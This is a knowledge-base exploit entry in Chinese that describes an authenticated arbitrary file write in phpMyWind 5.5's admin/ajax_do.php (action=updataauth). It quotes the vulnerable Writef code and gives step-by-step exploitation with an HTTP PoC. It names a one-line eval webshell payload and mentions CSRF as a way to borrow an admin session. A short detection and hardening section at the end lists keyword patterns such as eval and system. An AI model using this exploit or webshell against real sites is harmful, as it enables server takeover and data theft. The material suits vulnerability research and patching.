---
id: web-php-rce-phpmywind-ajax-updataauth-writef-auth-cache-webshell
title: phpMyWind 5.5 后台 ajax_do.php action=updataauth 任意文件写入：jsonStr 原样经 Writef 写入 data/cache/auth/auth_<cfg_auth_key>.php，网站标识码即 cfg_auth_key，访问即 webshell
type: scenario
domain: web
path: web/php/rce
technique: phpmywind-ajax-updataauth-writef-arbitrary-file-write
tags:
- php
- cms
- phpmywind
- arbitrary-file-write
- webshell
- rce
- backend
- code-audit
affected_versions: phpMyWind 5.5
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1380
  verified_at: '2026-12-18T22:02:28+08:00'
  notes: 已对照原文及图06/07/08核对：Writef 定义与全局搜索13条、ajax_do.php action=updataauth 的 fdir/fname 与 Writef($fdir.$fname,$jsonStr)、jsonStr 直接来自请求、网站标识码 NGiTaSMZWdNrwYQ 即 $cfg_auth_key、访问 data/cache/auth/auth_NGiTaSMZWdNrwYQ.php 输出 phpinfo 均一致；affected_versions=phpMyWind 5.5 取自原文标题；无 CVE。
url: /docs/web/php/rce/web-php-rce-phpmywind-ajax-updataauth-writef-auth-cache-webshell/
draft: false
kb_aliases:
- phpMyWind 任意文件写入
- phpMyWind Writef
- ajax_do updataauth
- auth_ 缓存 webshell
- phpMyWind cfg_auth_key
- phpMyWind 网站标识码 getshell
- phpMyWind updataauth getshell
---

## 一句话结论

phpMyWind 5.5 的 `include/common.func.php` 里 `Writef($file, $str, $mode='w')` 在文件可写或不存在时直接 `fopen/fwrite` 而不校验路径和内容；后台 `admin/ajax_do.php` 的 `action=updataauth` 分支把用户传入的 `jsonStr` 原样 `Writef` 到 `data/cache/auth/auth_<cfg_auth_key>.php`。`$cfg_auth_key` 就是后台「网站信息配置 → 核心设置」里的“网站标识码”字段值（管理员可见）；请求 `admin/ajax_do.php?action=updataauth&jsonStr=<?php phpinfo();?>` 写入后，访问 `data/cache/auth/auth_<cfg_auth_key>.php` 即执行 PHP，getshell。

## 原理

- **写文件原语**（`include/common.func.php`）：
  ```php
  function Writef($file,$str,$mode='w')
  {
      if(file_exists($file) && is_writable($file))
      { $fp = fopen($file, $mode); flock($fp, 3); fwrite($fp, $str); fclose($fp); return TRUE; }
      else if(!file_exists($file))
      { $fp = fopen($file, $mode); flock($fp, 3); fwrite($fp, $str); fclose($fp); }
      else { return FALSE; }
  }
  ```
  不校验文件后缀与内容，只要目标可写即可写任意字节。
- **可控调用点**：全局搜 `Writef` 共 13 条结果（含定义），第一处 `admin/ajax_do.php`：
  ```php
  if($action == 'updataauth')
  {
      $fdir  = PHPMYWIND_DATA.'/cache/auth/';
      $fname = 'auth_'.$cfg_auth_key.'.php';
      Writef($fdir.$fname, $jsonStr);
      echo TRUE;
      exit();
  }
  ```
  `$jsonStr` 完全来自请求参数，`$fname` 由全局配置 `$cfg_auth_key` 决定——文件名中的未知部分不是随机数，而是后台可见的“网站标识码”。
- **取 cfg_auth_key**：后台「网站信息配置 → 核心设置」页面的“网站标识码”字段即 `$cfg_auth_key`（页面右侧标注变量名），原文值为 `NGiTaSMZWdNrwYQ` → 文件名 `auth_NGiTaSMZWdNrwYQ.php`。
- **为什么能执行**：写入位置在 Web 根下的 `data/cache/auth/` 目录，`.php` 文件可被 HTTP 直接访问并由 PHP 解析；内容即攻击者给的 PHP 代码。
- 该分支本意是更新 auth 缓存（jsonStr 为缓存 JSON），但对内容不做任何约束。

## 触发条件

- phpMyWind 5.5；拥有后台会话（或借 CSRF 借管理员会话——该接口与多数后台接口一样无 CSRF 防护）。
- `data/cache/auth/` 目录存在且 Web 进程可写（正常安装即可写）。
- 知道 `$cfg_auth_key`（后台核心设置页可直接看到，或从数据库/配置取得）。
- `data/cache/auth/` 可被 Web 直接访问（原文环境可以）。

## 利用步骤

1. 登录后台，到「网站信息配置 → 核心设置」看“网站标识码”的值（即 `$cfg_auth_key`，原文 `NGiTaSMZWdNrwYQ`）。
2. 请求 `admin/ajax_do.php?action=updataauth&jsonStr=<?php phpinfo();?>`（原文即此 URL）。
3. 访问 `http://target/phpmywind_5.5/data/cache/auth/auth_<cfg_auth_key>.php`，PHP 执行（原文浏览器地址栏即此路径并显示 phpinfo）。
4. 把 jsonStr 换成一字马（`<?php eval($_REQUEST[0]);?>` 等），getshell。

## PoC

```http
GET /phpmywind_5.5/admin/ajax_do.php?action=updataauth&jsonStr=%3C%3Fphp%20phpinfo()%3B%3F%3E HTTP/1.1
Host: target
Cookie: <admin session>
```

```text
GET /phpmywind_5.5/data/cache/auth/auth_<cfg_auth_key>.php   -> phpinfo
```

## 变体与关联

- 同 CMS 另一处 Writef 写配置（number 变量注入 config.cache.php）：`web-php-rce-phpmywind-webconfig-number-varvalue-config-cache-injection`。
- 同模式（后台任意文件写 webshell）：`web-php-hadsky-filesmanager-arbitrary-file-write-getshell`、`web-php-eoffice-lang-trans-save-traversal-php-file-overwrite`。
- 同 CMS：`web-php-phpmywind-admin-update-filename-arbitrary-file-read`、`web-php-rce-phpmywind-string2array-attrstr-eval-attrid`。
- 变体：`$cfg_auth_key` 未知时可从后台设置页/数据库 webconfig 取得；jsonStr 也可能走 POST 提交。

## 检测与防御

- 修复：updataauth 的 jsonStr 不得直接落盘为 PHP——按 JSON 解析/白名单字段，或写入不可执行目录（Web 根外/非 .php 后缀）。
- 检测：`ajax_do.php?action=updataauth` 的 jsonStr 含 `<?php`、`eval`、`system` 等；`data/cache/` 出现被访问的 .php 文件或新写入的 PHP 内容。
- 加固：后台接口加 CSRF token；缓存目录禁止 PHP 解析（`php_flag engine off`/`open_basedir`）；限制后台来源 IP。
